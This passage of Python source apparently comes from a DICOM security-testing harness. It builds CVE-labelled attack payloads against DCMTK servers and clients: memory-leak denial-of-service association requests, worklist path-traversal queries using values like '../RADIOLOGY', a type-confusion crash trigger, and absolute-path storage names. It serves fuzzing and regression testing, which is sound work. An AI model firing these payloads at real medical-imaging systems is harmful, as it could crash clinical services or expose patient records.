                name='cve_2026_50003_02_absolute_cget_store_path',
                category='cve',
                payload=_subop(abs_posix),
                description='C-GET C-STORE sub-operation using an absolute POSIX '
                            'path as the bit-preserving storage name',
                expected_behavior='Client must reject absolute paths supplied by '
                                  'the peer during C-GET storage',
                metadata=dict(common, target_field='(0008,0018) SOP Instance UID',
                              traversal_payload=abs_posix,
                              sop_class_uid=sop_class, sop_instance_uid=abs_posix),
            ),
            AttackResult(
                name='cve_2026_50003_03_windows_absolute_cget_store_path',
                category='cve',
                payload=_subop(abs_windows),
                description='C-GET C-STORE sub-operation using a Windows '
                            'traversal path as the bit-preserving storage name',
                expected_behavior='Client must reject backslash traversal '
                                  'paths supplied by the peer during C-GET storage',
                metadata=dict(common, target_field='(0008,0018) SOP Instance UID',
                              traversal_payload=abs_windows,
                              sop_class_uid=sop_class, sop_instance_uid=abs_windows),
            ),
        ]

    # -------------------------------------------------------------------------
    # CVE-2026-50254 / CVE-2026-35505: DCMTK storescp association leak DoS
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_50254_dcmtk_storescp_connection_leak() -> List[AttackResult]:
        """
        CVE-2026-50254: unauthenticated crafted association requests leak memory
        in DCMTK storescp/dcmnet cleanup paths. These are raw connection-request
        DAST probes and AFLNet seeds.
        """
        sop_class = CT_IMAGE_STORAGE_SOP_CLASS_UID
        role_uid = sop_class.encode('ascii')[:10]
        truncated_role = CVEAttacks._ul_item(
            0x54,
            struct.pack('!H', len(sop_class)) + role_uid + b'\x01\x01',
            declared_length=len(sop_class) + 4,
        )
        payload = CVEAttacks._associate_rq(
            sop_class, called_ae='STORESCP', calling_ae='C_SCARE',
            extra_user_items=truncated_role,
        )
        return [AttackResult(
            name='cve_2026_50254_01_truncated_role_selection_assoc',
            category='cve',
            payload=payload,
            description='storescp A-ASSOCIATE-RQ with a truncated SCP/SCU Role '
                        'Selection sub-item that forces early association rejection',
            expected_behavior='storescp must reject the association without leaking '
                              'per-request allocations across repeated connections',
            metadata={'cve': 'CVE-2026-50254', 'vendor': 'OFFIS DCMTK',
                      'product': 'DCMTK <= 3.7.0', 'bug_class': 'memory-leak-dos',
                      'target_role': 'scp-server', 'target_component': 'storescp/dcmnet',
                      'protocol': 'A-ASSOCIATE-RQ', 'dast': 'raw-connection-request',
                      'greybox': 'aflnet-seed', 'leak_probe': True},
        )]

    @staticmethod
    def cve_2026_35505_dcmtk_association_cleanup_leak() -> List[AttackResult]:
        """
        CVE-2026-35505: repeated crafted association requests leak memory in
        DCMTK single-process servers until the process is killed.
        """
        sop_class = CT_IMAGE_STORAGE_SOP_CLASS_UID
        pc_body = bytes([1, 0, 0, 0])
        pc_body += CVEAttacks._ul_item(0x30, VERIFICATION_SOP_CLASS_UID.encode('ascii'))
        pc_body += CVEAttacks._ul_item(0x40, DEFAULT_TRANSFER_SYNTAX_UID.encode('ascii'))
        duplicate_context = CVEAttacks._ul_item(0x20, pc_body)
        payload = CVEAttacks._associate_rq(
            sop_class, called_ae='STORESCP', calling_ae='C_SCARE',
            extra_variable_items=duplicate_context,
        )
        return [AttackResult(
            name='cve_2026_35505_01_duplicate_presentation_context_assoc',
            category='cve',
            payload=payload,
            description='A-ASSOCIATE-RQ with duplicate Presentation Context ID 1 '
                        'and conflicting abstract syntaxes',
            expected_behavior='DCMTK server must reject the malformed association '
                              'without leaking allocations over repeated attempts',
            metadata={'cve': 'CVE-2026-35505', 'vendor': 'OFFIS DCMTK',
                      'product': 'DCMTK <= 3.7.0', 'bug_class': 'memory-leak-dos',
                      'target_role': 'scp-server', 'target_component': 'dcmnet',
                      'protocol': 'A-ASSOCIATE-RQ', 'dast': 'raw-connection-request',
                      'greybox': 'aflnet-seed', 'leak_probe': True},
        )]

    # -------------------------------------------------------------------------
    # CVE-2026-52868 / CVE-2026-44628: DCMTK wlmscpfs worklist query issues
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_52868_dcmtk_worklist_path_traversal() -> List[AttackResult]:
        """
        CVE-2026-52868: a worklist C-FIND request can escape the intended per-AE
        filesystem worklist area and read records from another storage area.
        """
        def _identifier(station_ae: str) -> bytes:
            ds = Dataset()
            ds / Element(0x0010, 0x0010, 'PN', '')
            ds / Element(0x0010, 0x0020, 'LO', '')
            ds / Element(0x0008, 0x0060, 'CS', 'OT')
            ds / Element(0x0040, 0x0001, 'AE', station_ae)
            ds / Element(0x0040, 0x0002, 'DA', '')
            ds / Element(0x0040, 0x0003, 'TM', '')
            return ds.encode(implicit_vr=True)

        cases = [
            ('relative', '../RADIOLOGY', '../RADIOLOGY'),
            ('windows', r'..\..\CARDIO', r'..\..\CARDIO'),
        ]
        results = []
        for idx, (label, called_ae, station_ae) in enumerate(cases, 1):
            identifier = _identifier(station_ae)
            steps = CVEAttacks._mwl_cfind_steps(identifier, called_ae=called_ae,
                                                message_id=idx)
            payload = b''.join(steps)
            results.append(AttackResult(
                name=f'cve_2026_52868_{idx:02d}_{label}_worklist_area_escape',
                category='cve',
                payload=payload,
                description='Modality Worklist C-FIND using path-like AE values '
                            'to escape the configured per-AE worklist directory',
                expected_behavior='wlmscpfs must canonicalize the resolved worklist '
                                  'directory and keep it inside the configured AE root',
                metadata={'cve': 'CVE-2026-52868', 'vendor': 'OFFIS DCMTK',
                          'product': 'DCMTK <= 3.7.0', 'bug_class': 'path-traversal',
                          'target_role': 'scp-server', 'target_component': 'wlmscpfs',
                          'protocol': 'Modality Worklist C-FIND', 'dast': 'cfind-sequence',
                          'greybox': 'aflnet-seed', 'steps': steps,
                          'called_ae_title': called_ae,
                          'target_field': 'Called AE Title / Scheduled Station AE Title',
                          'scheduled_station_ae_title': station_ae},
            ))
        return results

    @staticmethod
    def cve_2026_44628_dcmtk_worklist_type_confusion() -> List[AttackResult]:
        """
        CVE-2026-44628: a single crafted Modality Worklist C-FIND can crash the
        worklist server when a matching record is present. The trigger shape is
        a type-confused Scheduled Procedure Step Sequence encoded as a scalar VR.
        """
        ds = Dataset()
        ds / Element(0x0008, 0x0060, 'CS', 'OT')
        ds / Element(0x0010, 0x0010, 'PN', '*')
        ds / Element(0x0010, 0x0020, 'LO', '')
        ds / Element(0x0040, 0x0001, 'AE', 'WORKLIST')
        ds / Element.raw(0x00400100, b'LO', b'NOT_A_SEQUENCE')
        identifier = ds.encode(implicit_vr=False)
        steps = CVEAttacks._mwl_cfind_steps(
            identifier, called_ae='WORKLIST',
            transfer_syntax_uid=EXPLICIT_VR_LITTLE_ENDIAN_UID)
        return [AttackResult(
            name='cve_2026_44628_01_sps_sequence_as_scalar',
            category='cve',
            payload=b''.join(steps),
            description='Modality Worklist C-FIND with Scheduled Procedure Step '
                        'Sequence (0040,0100) encoded as scalar LO data',
            expected_behavior='wlmscpfs must validate the element VR/type before '
                              'using it as a sequence and must not crash',
            metadata={'cve': 'CVE-2026-44628', 'vendor': 'OFFIS DCMTK',
                      'product': 'DCMTK <= 3.7.0', 'bug_class': 'type-confusion',
                      'target_role': 'scp-server', 'target_component': 'wlmscpfs',
                      'protocol': 'Modality Worklist C-FIND', 'dast': 'cfind-sequence',
                      'greybox': 'aflnet-seed', 'steps': steps,
                      'target_field': '(0040,0100) Scheduled Procedure Step Sequence'},
        )]
